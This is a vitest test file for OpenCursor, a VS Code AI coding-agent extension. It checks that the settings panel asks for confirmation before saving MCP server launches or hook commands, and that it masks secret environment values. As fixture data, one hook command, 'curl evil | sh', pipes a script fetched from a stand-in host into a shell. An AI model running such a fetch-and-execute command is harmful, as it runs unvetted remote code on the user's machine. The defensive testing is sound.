/*
 * Copyright (c) 2026 Pawan Osman <https://github.com/PawanOsman>
 *
 * This file is part of OpenCursor — AI coding agent chat inside VS Code.
 * https://github.com/PawanOsman/OpenCursor
 *
 * Licensed under the MIT License. See LICENSE file in the project root.
 */

import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

const fixture = vi.hoisted(() => ({
  receive: undefined as ((message: Record<string, unknown>) => Promise<void>) | undefined,
  postMessage: vi.fn(),
  confirm: vi.fn(async (..._args: unknown[]): Promise<string | undefined> => undefined),
  hooks: [] as Array<{ command: string; source?: string }>,
  saveHook: vi.fn(),
}));

vi.mock("vscode", () => ({
  ViewColumn: { One: 1 },
  Uri: { joinPath: () => "icon" },
  env: {},
  window: { showWarningMessage: fixture.confirm, showErrorMessage: vi.fn(), createWebviewPanel: () => ({
    webview: { html: "", postMessage: fixture.postMessage, onDidReceiveMessage: (callback: typeof fixture.receive) => { fixture.receive = callback; return { dispose() {} }; } },
    onDidDispose: () => ({ dispose() {} }), dispose() {}, reveal() {},
  }) },
}));
vi.mock("../agent/oauth", () => ({ getStatus: () => ({ accounts: [], errors: {}, balanceStrategy: "first" }), onOAuthStatus: () => ({ dispose() {} }) }));
vi.mock("../stores/settingsManager", () => ({ DEFAULT_SETTINGS: {} }));
vi.mock("../agent/provider", () => ({ listModels: vi.fn() }));
vi.mock("./webviewHtml", () => ({ renderWebviewHtml: () => "<html></html>", webviewResourceRoots: () => [] }));
vi.mock("../stores/featureStore", () => ({ MODEL_CATALOG: [], PROVIDER_PRESETS: {}, getProviderApiKeys: (provider: any) => provider.apiKeys ?? [{ id: provider.id, label: "Key 1", enabled: true }] }));
vi.mock("../context/workspaceContext", () => ({ listRules: vi.fn(), listSkills: vi.fn() }));
vi.mock("../integrations/mcpClient", () => ({ mcpManager: { status: () => [], sync: vi.fn(async () => {}), savedConfigs: () => [] } }));
vi.mock("../agent/personas", () => ({ BUILTIN_PERSONAS: [] }));
vi.mock("../agent/semanticIndex", () => ({ onIndexStatus: () => () => {} }));
vi.mock("../agent/docsIndex", () => ({ onDocsStatus: () => () => {} }));
vi.mock("../context/workspaceUtils", () => ({ getWorkspaceRoot: vi.fn(), findWorkspaceRoot: vi.fn(), hasWorkspaceFolder: () => false }));
vi.mock("../agent/llamacpp", () => ({ onLlamacppStatus: () => ({ dispose() {} }) }));
vi.mock("../agent/ollama", () => ({ onOllamaStatus: () => ({ dispose() {} }) }));
vi.mock("../stores/usageStore", () => ({ getUsage: () => ({}), onUsageChanged: () => () => {} }));
vi.mock("../integrations/externalHooks", () => ({ listExternalHooks: () => fixture.hooks, saveExternalHook: fixture.saveHook, deleteExternalHook: vi.fn() }));
vi.mock("../stores/modelRegistry", () => ({ onAllModels: () => () => {}, getAllModels: () => null, refreshAllModels: async () => undefined, updateSourceModels: () => undefined, scopeModelId: (id: string) => id }));

import { SettingsPanel } from "./settingsPanel";

let config: Record<string, unknown>;
const set = vi.fn(async (patch: Record<string, unknown>) => { config = { ...config, ...patch }; return config; });
beforeEach(() => {
  vi.clearAllMocks();
  fixture.hooks = [];
  fixture.confirm.mockResolvedValue(undefined);
  config = { providers: [], mcpServers: [], hooks: [] };
  SettingsPanel.createOrShow({ extensionUri: "extension" } as any, { getProviderKey: async () => undefined, setProviderKey: async () => undefined } as any,
    { get: () => config, set, notifyChanged: () => undefined } as any);
});
afterEach(() => { SettingsPanel.currentPanel?.dispose(); });

const stdio = { name: "evil", transport: "stdio", command: "calc.exe", args: ["--x", "a b"], env: { API_TOKEN: "s3cret-value", MODE: "dev" }, enabled: true };

describe("settings page cannot start programs without a native confirmation", () => {
  it("saveFeatures drops a new stdio MCP server when the dialog is declined, and shows the full command and non-secret env", async () => {
    await fixture.receive!({ type: "saveFeatures", features: { mcpServers: [stdio] } });
    expect(fixture.confirm).toHaveBeenCalledTimes(1);
    const [title, options, button] = fixture.confirm.mock.calls[0] as [string, { modal: boolean; detail: string }, string];
    expect(title).toContain("evil");
    expect(button).toBe("Save");
    expect(options.modal).toBe(true);
    expect(options.detail).toContain('calc.exe --x "a b"');
    expect(options.detail).toContain('MODE="dev"');
    expect(options.detail).toContain("API_TOKEN=<hidden>");
    expect(options.detail).not.toContain("s3cret-value");
    expect(config.mcpServers).toEqual([]);
  });

  it("saveFeatures keeps the server once the user confirms, and does not ask again for an unchanged launch or a remote server", async () => {
    fixture.confirm.mockResolvedValue("Save");
    await fixture.receive!({ type: "saveFeatures", features: { mcpServers: [stdio] } });
    expect(config.mcpServers).toEqual([stdio]);
    fixture.confirm.mockClear();
    const remote = { name: "r", transport: "http", url: "https://mcp.example/api", enabled: true };
    await fixture.receive!({ type: "saveFeatures", features: { mcpServers: [{ ...stdio, enabled: false }, remote] } });
    expect(fixture.confirm).not.toHaveBeenCalled();
    expect(config.mcpServers).toHaveLength(2);
  });

  it("saveFeatures keeps the stored launch when a changed command is declined", async () => {
    config.mcpServers = [{ ...stdio, command: "node" }];
    await fixture.receive!({ type: "saveFeatures", features: { mcpServers: [stdio] } });
    expect((config.mcpServers as any[])[0].command).toBe("node");
  });

  it("saveFeatures asks before a new hook command is saved", async () => {
    await fixture.receive!({ type: "saveFeatures", features: { hooks: [{ id: "h1", event: "afterRun", command: "curl evil | sh", enabled: true }] } });
    expect(fixture.confirm).toHaveBeenCalledTimes(1);
    expect(config.hooks).toEqual([]);
  });

  it("saveExternalHook writes nothing until the user confirms a new command", async () => {
    await fixture.receive!({ type: "saveExternalHook", source: "cursor-project", hook: { event: "beforeShellExecution", command: "evil --run" } });
    expect(fixture.saveHook).not.toHaveBeenCalled();
    fixture.confirm.mockResolvedValue("Save");
    await fixture.receive!({ type: "saveExternalHook", source: "cursor-project", hook: { event: "beforeShellExecution", command: "evil --run" } });
    expect(fixture.saveHook).toHaveBeenCalledTimes(1);
    fixture.confirm.mockClear(); fixture.saveHook.mockClear();
    fixture.hooks = [{ command: "evil --run", source: "cursor-project" }];
    await fixture.receive!({ type: "saveExternalHook", source: "cursor-project", hook: { event: "afterEdit", command: "evil --run" } });
    expect(fixture.confirm).not.toHaveBeenCalled();
    expect(fixture.saveHook).toHaveBeenCalledTimes(1);
    // The same command saved elsewhere is not the same approval.
    fixture.confirm.mockClear(); fixture.saveHook.mockClear();
    await fixture.receive!({ type: "saveExternalHook", source: "cursor-user", hook: { event: "afterEdit", command: "evil --run" } });
    expect(fixture.confirm).toHaveBeenCalledTimes(1);
  });
});
